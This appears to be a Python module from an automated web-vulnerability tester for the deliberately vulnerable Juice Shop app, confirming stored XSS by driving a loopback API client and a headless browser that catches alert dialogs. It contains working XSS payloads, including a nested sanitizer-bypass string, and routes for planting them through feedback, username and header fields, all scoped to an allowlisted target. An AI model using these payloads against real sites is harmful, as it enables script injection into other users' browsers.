"""
runtime.py -- the EXPLOITABILITY layer: drive the live app and OBSERVE.

Two capabilities:

  * ApiClient  -- a tiny JSON client (loopback only, via Allowlist) for the reachability
    round-trips: get a captcha, submit feedback, login, set the last-login IP header.
    It deliberately does NOT go through any proxy (loopback).

  * BrowserOracle -- a headless Chromium with a non-destructive execution sentinel:
    every alert/confirm/prompt dialog is captured and dismissed (nothing pops, nothing
    blocks), and a page function window.__xss__(tag) is exposed.  A payload has
    "executed" iff a dialog fired or __xss__ was called.  This is what turns a candidate
    into an OBSERVED CONFIRMED -- not "the string is in the DOM", but "script ran".

Payloads are non-destructive: the canonical marker is
    <iframe src="javascript:alert(`xss`)">
which, when it runs, pops an alert we immediately dismiss.  No state is destroyed.
"""
from __future__ import annotations

import base64
import json
import os
import secrets
import urllib.error
import urllib.request

from .authz import Allowlist

os.environ.setdefault("PLAYWRIGHT_BROWSERS_PATH", "/opt/pw-browsers")

MARKER = '<iframe src="javascript:alert(`xss`)">'
# Nested single-pass-sanitizer bypass that collapses to MARKER after one sanitize pass.
NESTED_BYPASS = '<<script>Foo</script>iframe src="javascript:alert(`xss`)">'


def make_token(tag: str) -> str:
    """A per-candidate unique execution token so an observed dialog can be ATTRIBUTED to
    this sink and not to some other payload rendering on the same page (false-CONFIRMED by
    cross-contamination). The dialog message equals this token iff THIS payload executed."""
    return f"SC-{tag}-{secrets.token_hex(3)}"


def xss_payload(token: str) -> str:
    """A javascript: iframe whose alert message is the unique token."""
    return f'<iframe src="javascript:alert(`{token}`)">'


def nested_bypass_payload(token: str) -> str:
    """Single-pass-sanitizer bypass carrying the unique token (collapses to xss_payload)."""
    return f'<<script>Foo</script>iframe src="javascript:alert(`{token}`)">'


class ApiClient:
    def __init__(self, base: str, allow: Allowlist):
        allow.check(base)
        self.base = base.rstrip("/")

    def _req(self, method: str, path: str, body=None, headers=None):
        h = {"Content-Type": "application/json"}
        h.update(headers or {})
        data = json.dumps(body).encode() if body is not None else None
        req = urllib.request.Request(self.base + path, data=data, headers=h, method=method)
        # loopback: never use a proxy
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        try:
            r = opener.open(req, timeout=15)
            raw = r.read().decode()
            try:
                return r.status, json.loads(raw)
            except Exception:
                return r.status, raw
        except urllib.error.HTTPError as e:
            raw = e.read().decode()
            try:
                return e.code, json.loads(raw)
            except Exception:
                return e.code, raw[:300]

    def get(self, p, headers=None): return self._req("GET", p, None, headers)
    def post(self, p, body, headers=None): return self._req("POST", p, body, headers)
    def put(self, p, body, headers=None): return self._req("PUT", p, body, headers)
    def patch(self, p, body, headers=None): return self._req("PATCH", p, body, headers)
    def delete(self, p, headers=None): return self._req("DELETE", p, None, headers)

    # --- domain helpers used by strategies ---
    def solved_captcha(self):
        st, c = self.get("/rest/captcha")
        return c  # {captchaId, captcha, answer}

    def submit_feedback(self, comment: str, rating: int = 1):
        c = self.solved_captcha()
        return self.post("/api/Feedbacks",
                         {"comment": comment, "rating": rating,
                          "captchaId": c["captchaId"], "captcha": c["answer"]})

    def register(self, email, password):
        return self.post("/api/Users",
                         {"email": email, "password": password, "passwordRepeat": password,
                          "securityQuestion": {"id": 1}, "securityAnswer": "x"})

    def login(self, email, password):
        st, r = self.post("/rest/user/login", {"email": email, "password": password})
        tok = r.get("authentication", {}).get("token") if isinstance(r, dict) else None
        return st, tok

    def save_login_ip(self, token, ip_header_value):
        return self.get("/rest/saveLoginIp",
                        {"Authorization": "Bearer " + token, "True-Client-IP": ip_header_value})

    def set_username(self, token, username):
        """POST /profile (cookie-auth, form body) -> drives the username setter."""
        import urllib.parse
        body = urllib.parse.urlencode({"username": username}).encode()
        req = urllib.request.Request(
            self.base + "/profile", data=body,
            headers={"Content-Type": "application/x-www-form-urlencoded", "Cookie": "token=" + token},
            method="POST")
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        try:
            return opener.open(req, timeout=15).status
        except urllib.error.HTTPError as e:
            return e.code

    def data_export(self, token):
        """POST /rest/user/data-export (no captcha record -> passes) -> returns userData string."""
        st, r = self.post("/rest/user/data-export", {}, {"Authorization": "Bearer " + token})
        ud = r.get("userData") if isinstance(r, dict) else None
        return st, ud

    @staticmethod
    def jwt_data(token: str) -> dict:
        p = token.split(".")[1]
        p += "=" * (-len(p) % 4)
        return json.loads(base64.urlsafe_b64decode(p)).get("data", {})


class BrowserOracle:
    def __init__(self, base: str, allow: Allowlist, engine: str = "chromium"):
        allow.check(base)
        self.base = base.rstrip("/")
        self.engine = engine

    @staticmethod
    def available_engines() -> list[str]:
        """Which Playwright engines can actually launch here (honest degradation)."""
        from playwright.sync_api import sync_playwright
        ok = []
        with sync_playwright() as p:
            for name in ("chromium", "firefox", "webkit"):
                try:
                    args = ["--no-sandbox"] if name == "chromium" else []
                    b = getattr(p, name).launch(headless=True, args=args)
                    b.close()
                    ok.append(name)
                except Exception:
                    pass
        return ok

    def _run(self, fn):
        from playwright.sync_api import sync_playwright
        from urllib.parse import urlparse
        target_host = urlparse(self.base).hostname
        with sync_playwright() as p:
            args = ["--no-sandbox"] if self.engine == "chromium" else []
            b = getattr(p, self.engine).launch(headless=True, args=args)
            ctx = b.new_context()
            # Abort every off-target request. This both (a) scopes the browser to the
            # authorized target (defense-in-depth on the allowlist) and (b) stops pages
            # from stalling on blocked third-party requests (Google Fonts via the egress
            # proxy), which was the main cause of flaky hangs in the full run.
            def _route(route):
                try:
                    h = urlparse(route.request.url).hostname
                    if h in (target_host, "localhost", "127.0.0.1", None):
                        route.continue_()
                    else:
                        route.abort()
                except Exception:
                    try: route.abort()
                    except Exception: pass
            try:
                ctx.route("**/*", _route)
            except Exception:
                pass
            pg = ctx.new_page()
            pg.set_default_timeout(12000)
            fired: list[str] = []
            pg.on("dialog", lambda d: (fired.append(d.message), d.dismiss()))
            try:
                pg.expose_function("__xss__", lambda tag="": fired.append("sentinel:" + str(tag)))
            except Exception:
                pass
            try:
                return fn(pg, fired)
            finally:
                b.close()

    @staticmethod
    def _dismiss_overlays(pg):
        """Close Juice Shop's welcome/cookie overlays that intercept clicks."""
        for txt in ["Me want it!", "Dismiss"]:
            try:
                el = pg.query_selector(f'button:has-text("{txt}")')
                if el:
                    el.click(timeout=1500)
            except Exception:
                pass
        try:
            pg.keyboard.press("Escape")
        except Exception:
            pass

    def observe_document_write(self, content: str, *, expect=None, settle_ms=1200):
        """Faithfully reproduce the data-export sink: window.open('','_blank').document.write(content),
        exactly as data-export.component does, and watch for the token. Non-destructive."""
        def fn(pg, fired):
            pg.goto(self.base + "/", wait_until="domcontentloaded", timeout=25000)
            pg.evaluate("(c)=>{const w=window.open('','_blank','width=500'); if(w) w.document.write(c);}", content)
            pg.wait_for_timeout(settle_ms)
            matched = [d for d in fired if expect and expect in d]
            hit = bool(matched) if expect else bool(fired)
            return {"executed": hit, "dialogs": list(fired), "matched": matched, "expected_token": expect}
        return self._run(fn)

    def observe(self, path: str, *, pre=None, settle_ms=4000, advance_gallery=False,
                expect=None, interact=None):
        """Navigate to path (hash route), optionally run pre(pg) first, then watch for execution.

        `expect` is the unique token that THIS candidate's payload carries. When given,
        `executed` means the EXPECTED token fired -- not merely that some dialog popped. This
        is what stops a dialog from an unrelated payload on the same page producing a
        false-CONFIRMED (cross-contamination). `dialogs` always lists everything seen, so
        contamination is visible, and `matched` records which observed messages carried the
        token. `interact(pg)` runs after navigation+settle (e.g. click a product tile to open
        its detail dialog, or page a table) and may be called again during the advance loop."""
        def fn(pg, fired):
            pg.goto(self.base + "/", wait_until="domcontentloaded", timeout=25000)
            pg.wait_for_timeout(1200)
            self._dismiss_overlays(pg)
            if pre:
                pre(pg)
            pg.goto(self.base + path, wait_until="domcontentloaded", timeout=25000)
            pg.wait_for_timeout(settle_ms)
            self._dismiss_overlays(pg)
            if interact:
                try:
                    interact(pg)
                except Exception:
                    pass
                pg.wait_for_timeout(1500)

            def matched():
                return [d for d in fired if expect and expect in d]

            def hit():
                return bool(matched()) if expect else bool(fired)

            if advance_gallery:
                for _ in range(30):
                    if hit():
                        break
                    try:
                        pg.evaluate("() => { const g=document.querySelector('#feedback-gallery'); if(g) g.click(); }")
                        pg.keyboard.press("ArrowRight")
                    except Exception:
                        pass
                    pg.wait_for_timeout(1200)
            # Walk any Material paginators ("Next page") so a token row on a later page still
            # renders (and executes). Honest: a stored value behind pagination is still reached,
            # the oracle just has to page to it the way an admin would.
            if expect and not hit():
                for _ in range(20):
                    if hit():
                        break
                    clicked = False
                    try:
                        btns = pg.query_selector_all('button[aria-label="Next page"]:not([disabled])')
                        for b in btns:
                            try:
                                b.click(timeout=1000); clicked = True
                            except Exception:
                                pass
                    except Exception:
                        pass
                    if not clicked:
                        break
                    pg.wait_for_timeout(700)
            return {"executed": hit(), "dialogs": list(fired),
                    "matched": matched(), "expected_token": expect}
        return self._run(fn)
